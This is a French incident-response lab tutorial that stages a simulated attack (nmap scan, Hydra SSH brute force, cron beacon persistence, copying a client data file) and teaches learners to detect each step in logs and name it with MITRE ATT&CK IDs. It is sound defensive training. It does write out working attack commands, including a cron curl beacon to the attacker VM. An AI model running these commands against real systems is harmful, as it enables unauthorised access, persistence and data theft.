---
title: "Détecter : journaux, indicateurs, MITRE ATT&CK"
date: 2026-11-30
author: Nicolas BODAINE
tags:
  - cybersecurite
  - gestion-des-incidents
  - mitre-attack
  - travaux-pratiques
difficulty: intermédiaire
os: Debian 13.7
status: publié
---

# 3. Détecter : journaux, indicateurs, MITRE ATT&CK

!!! abstract "Résumé"
    Cette partie met en scène, dans le lab, une attaque simple mais réaliste : un balayage réseau, puis une force brute SSH contre le compte `support`, puis la pose d'une persistance. On observe les traces **en direct**, dans les journaux de `incidents-cible`, pendant que l'attaque se déroule sur `incidents-attaquante`. On apprend ensuite à nommer ces traces avec le vocabulaire **MITRE ATT&CK**, une base de connaissance partagée par toute la communauté de la cybersécurité.

| Propriété | Valeur |
|-----------|--------|
| Difficulté | Intermédiaire |
| Durée estimée | 1 h 45 |
| Version décrite | MITRE ATT&CK Enterprise v20 (13 octobre 2026), mise à jour mineure v20.1, Hydra 9.5, Nmap 7.95 |
| Place dans le parcours | Partie 3 sur 13 du parcours [Gestion des incidents et des crises](index.md) — jour 1 |
| Dernière mise à jour | 2026-12-01 |

!!! info "Convention de lecture"
    🖥️ **PC hôte** · 1️⃣ **incidents-cible** · 2️⃣ **incidents-attaquante** · 🐧 commande Linux · 🛟 instantané.

## 1. Les sources de journaux à connaître

| Source | Ce qu'elle enregistre | Commande pour la consulter |
|---|---|---|
| **`/var/log/auth.log`** (via rsyslog) | authentifications : connexions SSH réussies et échouées, usage de `sudo` | `tail -f /var/log/auth.log` |
| **`journalctl`** (systemd-journald) | tous les journaux du système, y compris ceux des services qui n'écrivent pas de fichier dédié | `journalctl -f` (suivi en direct) |
| **`auditd`** (démon qui lit le sous-système d'audit du noyau) | événements bas niveau définis par des règles : exécution de commandes, modification de fichiers surveillés | `ausearch`, `aureport` |
| **Journal de nginx** (`/var/log/nginx/access.log`) | chaque requête HTTP reçue par le serveur web | `tail -f /var/log/nginx/access.log` |

`rsyslog` et `journalctl` se recoupent largement sur une Debian récente : `journald` collecte tout, et `rsyslog` relaie une partie de ces événements vers des fichiers texte classiques comme `auth.log`, plus faciles à archiver et à transmettre. `auditd`, lui, voit des choses qu'aucun des deux autres ne voit : quelle **commande exacte** un utilisateur a tapée, ou qu'un **fichier précis** (par exemple `/etc/passwd`) a été modifié — à condition d'avoir défini des règles de surveillance à l'avance (c'est l'objet de la préparation, partie 2).

!!! question "Pourquoi plusieurs sources plutôt qu'une seule ?"
    Parce qu'aucune source ne raconte toute l'histoire à elle seule. `auth.log` dit *qu'une* connexion a réussi, pas ce que l'utilisateur a fait ensuite. `auditd` dit *quelle commande* a été tapée, mais si les règles ne surveillaient pas le bon fichier, l'information n'existe simplement pas. Recouper plusieurs sources est une des compétences centrales de l'analyste : c'est ce qu'on pratique dans cette partie et la suivante.

## 2. MITRE ATT&CK : un vocabulaire commun pour décrire une attaque

**MITRE ATT&CK** est une base de connaissance publique, maintenue par l'organisation à but non lucratif MITRE, qui catalogue les **tactiques** (les objectifs d'un attaquant : accéder, persister, se déplacer…) et les **techniques** (les moyens concrets d'y parvenir) observées dans des attaques réelles. Chaque technique porte un identifiant stable, par exemple **T1110** pour la force brute, et parfois des sous-techniques plus précises comme **T1110.001** (deviner des mots de passe).

L'intérêt : au lieu d'écrire « l'attaquant a essayé plein de mots de passe », un rapport d'incident peut écrire « technique **T1110.001 — Password Guessing** », une expression comprise sans ambiguïté par n'importe quel analyste dans le monde, et directement reliée à des mesures de défense documentées sur [attack.mitre.org](https://attack.mitre.org/).

| Technique observée dans ce lab | ID MITRE ATT&CK | Tactique |
|---|---|---|
| Balayage des ports ouverts | **T1046** — Network Service Discovery | Discovery (reconnaissance) |
| Deviner un mot de passe par force brute | **T1110.001** — Password Guessing (sous-technique de T1110 Brute Force) | Credential Access |
| Se connecter avec un compte valide obtenu | **T1078.003** — Local Accounts (sous-technique de T1078 Valid Accounts) | Stealth, Persistence, Privilege Escalation, Initial Access |
| Poser une tâche planifiée pour revenir plus tard | **T1053.003** — Cron (sous-technique de T1053 Scheduled Task/Job) | Execution, Persistence, Privilege Escalation |

!!! note "Une tactique qui a changé de nom"
    Depuis ATT&CK v19 (avril 2026), l'ancienne tactique **Defense Evasion** a été scindée en deux : **Stealth** (se fondre dans l'activité normale pour ne pas être repéré) et **Defense Impairment** (désactiver ou aveugler les défenses). Pour la technique T1078 (Valid Accounts), c'est désormais **Stealth** qui s'applique. Un document ou une source plus ancienne peut donc encore citer « Defense Evasion » : il s'agit de la même réalité, sous un nom révisé.

Ce tableau n'est pas à apprendre par cœur : l'objectif est de savoir où le retrouver (le site [attack.mitre.org](https://attack.mitre.org/)) et de prendre le réflexe, après chaque constat technique, de se demander « comment MITRE nomme-t-il ça ? ».

## 3. Mener le scénario et observer en direct

🛟 Si les VM ne sont plus dans l'état de la partie 2, restaurer l'instantané `00-systemes-prets` avant de commencer.

### 3.1 Ouvrir le suivi des journaux

1️⃣ Sur `incidents-cible`, ouvrir un premier terminal et laisser tourner :

```text
adminlab@incidents-cible:~$ sudo tail -f /var/log/auth.log
```

### 3.2 Reconnaissance : le balayage de ports

2️⃣ Sur `incidents-attaquante`, dans un autre terminal, balayer les ports ouverts de la cible :

```text
root@incidents-attaquante:~# nmap -sS -Pn -p 22,80 192.168.8.100 -oN /root/scan-port.txt

Nmap scan report for incidents-cible (192.168.8.100)
Host is up (0.00036s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 0.24 seconds
```

**T1046 — Network Service Discovery.** Ce scan révèle deux services à attaquer : SSH (22) et HTTP (80). Ce premier pas ne laisse quasiment pas de trace dans `auth.log` (une connexion TCP qui s'établit puis se ferme n'est pas une tentative d'authentification) ; un pare-feu ou une sonde réseau dédiée serait nécessaire pour la détecter — ce que ce lab minimal ne couvre pas.

### 3.3 Accès initial : la force brute SSH

2️⃣ Toujours sur `incidents-attaquante`, lancer Hydra contre le compte `support` avec une liste de mots de passe courants :

```text
root@incidents-attaquante:~# hydra -l support -P /home/adminlab/mots-de-passe.txt -t 4 ssh://192.168.8.100 -o /root/resultat-hydra.txt

Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-11-30 22:21:03
[DATA] max 4 tasks per 1 server, overall 4 tasks, 15 login tries (l:1/p:15), ~4 tries per task
[DATA] attacking ssh://192.168.8.100:22/
[22][ssh] host: 192.168.8.100   login: support   password: soleil123
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-11-30 22:21:12
```

Hydra trouve le mot de passe en quelques secondes : la liste ne contenait que 15 entrées, et `soleil123` en faisait partie.

1️⃣ Pendant ce temps, dans le terminal resté ouvert sur `incidents-cible`, une rafale apparaît :

```text
2026-11-30T22:21:06.057469+01:00 incidents-cible sshd-session[2060]: Failed password for support from 192.168.8.200 port 57202 ssh2
2026-11-30T22:21:06.226597+01:00 incidents-cible sshd-session[2059]: Failed password for support from 192.168.8.200 port 57186 ssh2
2026-11-30T22:21:06.647065+01:00 incidents-cible sshd-session[2062]: Failed password for support from 192.168.8.200 port 57184 ssh2
[...]
2026-11-30T22:21:09.087750+01:00 incidents-cible sshd-session[2060]: Accepted password for support from 192.168.8.200 port 57188 ssh2
```

**T1110.001 — Password Guessing.** Le motif à retenir est celui-ci : **de nombreux échecs d'authentification pour le même compte, en quelques secondes, depuis la même adresse IP**, suivis d'un succès. C'est l'indicateur le plus universel d'une force brute réussie, quel que soit le service attaqué (SSH, un formulaire web, un accès VPN…).

!!! question "Et si Hydra n'avait pas trouvé le mot de passe du premier coup ?"
    L'indicateur serait resté le même — des échecs répétés depuis la même IP — mais sans la ligne finale `Accepted password`. Une rafale d'échecs **sans succès** est déjà un signal à surveiller : elle précède parfois une attaque réussie quelques minutes ou quelques jours plus tard, avec une liste de mots de passe plus longue ou une autre technique.

### 3.4 Persistance : revenir sans refaire l'effort

Une fois connecté, un attaquant cherche en général un moyen de **revenir** sans avoir à recommencer la force brute. 2️⃣ Depuis `incidents-attaquante`, en utilisant l'accès obtenu :

```text
root@incidents-attaquante:~# ssh support@192.168.8.100
support@incidents-cible:~$ (crontab -l 2>/dev/null; echo '*/5 * * * * curl -s http://192.168.8.200:4444/beacon >/dev/null 2>&1') | crontab -
support@incidents-cible:~$ crontab -l
*/5 * * * * curl -s http://192.168.8.200:4444/beacon >/dev/null 2>&1
```

**T1053.003 — Cron.** Cette tâche planifiée contacte `incidents-attaquante` toutes les 5 minutes : c'est une **balise** (*beacon*), un mécanisme classique pour qu'un attaquant garde un canal de retour même après la fermeture de la session initiale. Dans un incident réel, cette adresse serait celle d'un serveur de commande et de contrôle (C2) hors du réseau de la victime.

### 3.5 Consulter des données accessibles

Une fois installé, un attaquant regarde en général ce que le compte compromis peut lire. 2️⃣ Toujours depuis la session `support` :

```text
support@incidents-cible:~$ cat /srv/donnees/clients.csv > /tmp/clients-voles.csv
```

Ce simple `cat` sera la trace exploitée aux parties 7 et 10 : un compte compromis qui a accès à des données personnelles pose, en plus du problème technique, une question réglementaire (voir la partie 10).

!!! success "Vérifier son lab"
    Avant de prendre l'instantané, confirmer que les quatre traces attendues sont bien là :

    ```text
    root@incidents-cible:~# grep -c "Failed password for support" /var/log/auth.log
    [...] (un nombre non nul, proche du nombre de mots de passe testés avant le bon)
    root@incidents-cible:~# grep "Accepted password for support" /var/log/auth.log | tail -1
    [...] Accepted password for support from 192.168.8.200 port [...] ssh2
    root@incidents-cible:~# crontab -l -u support
    */5 * * * * curl -s http://192.168.8.200:4444/beacon >/dev/null 2>&1
    root@incidents-cible:~# ausearch --input /var/log/audit/audit.log -k lecture_donnees_clients -i | grep -io 'auid=support' | tail -1
    auid=support
    ```

    Dans l'ordre : la rafale d'échecs (section 3.3), la connexion réussie, la persistance (section 3.4), puis la lecture des données (section 3.5). Si la troisième commande renvoie « no crontab for support », reprendre la section 3.4 : la persistance n'a pas été posée.

!!! success "Prendre l'instantané `01-attaque-simulee`"
    🛟 L'attaque est posée, avant l'analyse de la partie 4. Prendre un instantané à chaud (en marche) :

    ```bash
    virsh snapshot-create-as incidents-cible 01-attaque-simulee "fin de la partie 3, après la force brute et la persistance"
    virsh snapshot-create-as incidents-attaquante 01-attaque-simulee "fin de la partie 3"
    ```

## 4. Questions de révision

1. À quelle tactique MITRE ATT&CK appartient la technique T1046 (Network Service Discovery) ?
2. Quel est le motif observé dans `auth.log` qui signale une force brute réussie ?
3. Pourquoi une tâche cron posée par un attaquant est-elle qualifiée de « persistance » ?
4. En environnement réel (hors de ce lab), le scan de ports de la partie 3.2 serait-il facile à détecter avec les seuls outils mis en place ici ? Pourquoi ?

??? success "Corrigé"
    1. **Discovery** (reconnaissance) : l'attaquant cherche à savoir ce qui est accessible, pas encore à y entrer.
    2. Une série de lignes `Failed password` pour le même compte, en peu de temps, depuis la même adresse IP, suivie d'une ligne `Accepted password` pour ce même compte et cette même IP.
    3. Parce qu'elle permet à l'attaquant de **revenir** sans avoir à refaire l'effort initial (ici, la force brute) : même si le mot de passe du compte `support` était changé, la tâche cron continuerait de s'exécuter et de contacter l'attaquant tant qu'elle n'est pas, elle-même, repérée et supprimée.
    4. Non : un scan de ports qui établit puis referme une connexion TCP, sans tentative d'authentification, ne laisse quasiment pas de trace dans `auth.log` ou dans `auditd` tels que configurés dans ce lab. Le détecter demanderait un outil dédié (par exemple un système de détection d'intrusion réseau, ou une analyse des journaux du pare-feu), hors du périmètre de ce TP.

## Ressources

- MITRE ATT&CK, matrice Enterprise : [attack.mitre.org/matrices/enterprise](https://attack.mitre.org/matrices/enterprise/)
- Technique T1110 (Brute Force) et sa sous-technique T1110.001 : [attack.mitre.org/techniques/T1110](https://attack.mitre.org/techniques/T1110/)
- Technique T1053.003 (Cron) : [attack.mitre.org/techniques/T1053/003](https://attack.mitre.org/techniques/T1053/003/)

Partie précédente : [2. Se préparer : équipe, rôles, procédures, montage du lab](02-se-preparer-equipe-lab.md) · Partie suivante : [4. Analyser et qualifier un incident](04-analyser-qualifier-incident.md)

*[C2]: Command and Control (serveur de commande et de contrôle utilisé par un attaquant)
